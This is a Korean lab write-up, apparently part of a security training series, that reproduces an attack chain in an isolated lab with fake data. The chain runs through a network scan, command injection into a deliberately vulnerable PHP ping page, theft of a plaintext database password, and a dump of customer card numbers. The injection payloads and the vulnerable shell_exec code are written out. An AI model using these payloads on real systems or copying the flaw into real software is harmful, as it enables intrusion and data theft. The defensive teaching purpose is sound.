# 3. 공격 재현

**시나리오:** 직원 PC가 악성코드에 감염됐다. 공격자가 이 PC를 원격 조종한다. VPN이 켜져 있으니 공격자도 사내망 안에 있는 셈이다.

> 데이터·카드번호는 전부 가짜이며, 외부와 격리된 VirtualBox 안에서만 재현했다.

## A. 정찰 — 어디가 열려 있나

직원 PC(Windows)에서:

```powershell
foreach ($t in "192.168.10.10:22","192.168.10.10:80","192.168.10.20:22","192.168.10.20:3306") {
  $h,$p = $t.Split(":")
  $r = Test-NetConnection $h -Port $p -WarningAction SilentlyContinue
  "{0,-15} {1,-5} {2}" -f $h,$p,$r.TcpTestSucceeded
}
```

결과: **네 개 모두 True.** 웹·SSH·DB가 전부 보인다. VPN "전부 허용"(나쁜 습관 7) 때문.

## B. 명령어 삽입 — 웹 서버에서 임의 명령

사내 포털의 **네트워크 점검** 칸은 입력값을 셸에 그대로 붙인다:

```php
echo shell_exec("ping -c 2 " . $_GET['host']);
```

포털 입력:

```
127.0.0.1; id
```

실제 실행: `ping -c 2 127.0.0.1; id` — `;`는 "앞 명령 끝나면 다음도 실행". 결과:

```
uid=48(apache) gid=48(apache) groups=48(apache) context=system_u:system_r:httpd_t:s0
```

**apache 권한으로 공격자 명령이 실행됐다.** 끝의 `context=...httpd_t`가 SELinux 이름표 — 나중에 이게 공격자가 할 수 있는 일을 제한한다.

## C → D. 비밀번호 탈취

```
127.0.0.1; grep DB_ config.php
```

결과:

```
define('DB_HOST', '192.168.10.20');
define('DB_USER', 'webapp');
define('DB_PASS', 'Webapp123!');
define('DB_NAME', 'corp');
```

DB 비밀번호가 평문으로 나온다 (나쁜 습관 5). apache가 자기 웹 폴더 파일을 읽는 건 정상 동작이라 SELinux도 막지 않는다.

## E. 고객 정보 유출

web에는 확인용으로 깔아둔 DB 클라이언트(`mysql`)가 있다. 훔친 비번으로 web→db 직접 접속:

```
127.0.0.1; mysql -h 192.168.10.20 -u webapp -pWebapp123! -e "SELECT * FROM corp.customers"
```

포털 화면은 이름·전화번호만 보여줬지만, `SELECT *`는 **카드번호까지** 전부 가져온다. 계정이 전체 권한(나쁜 습관 2)이고 DB가 사내 전체 개방(나쁜 습관 4)이라 막는 게 없다.

## 공격 체인 요약

```
감염된 직원 PC (VPN)
  → [A] VPN 전부 허용으로 사내망 정찰          (나쁜 습관 7)
  → [B] 포털 명령어 삽입 → apache 권한          (코드 취약점)
  → [C] apache 권한으로 명령 실행
  → [D] config.php 비밀번호 평문 탈취           (나쁜 습관 5)
  → [E] web→db SELECT * 로 카드번호 유출        (나쁜 습관 1·2·4)
```

직원 PC 한 대 감염에서 고객 카드번호 유출까지, 한 번도 안 막혔다.
**어느 한 지점만 막았어도 거기서 끊겼다** — 심층 방어의 출발점.

방어: [04-defense.md](04-defense.md)
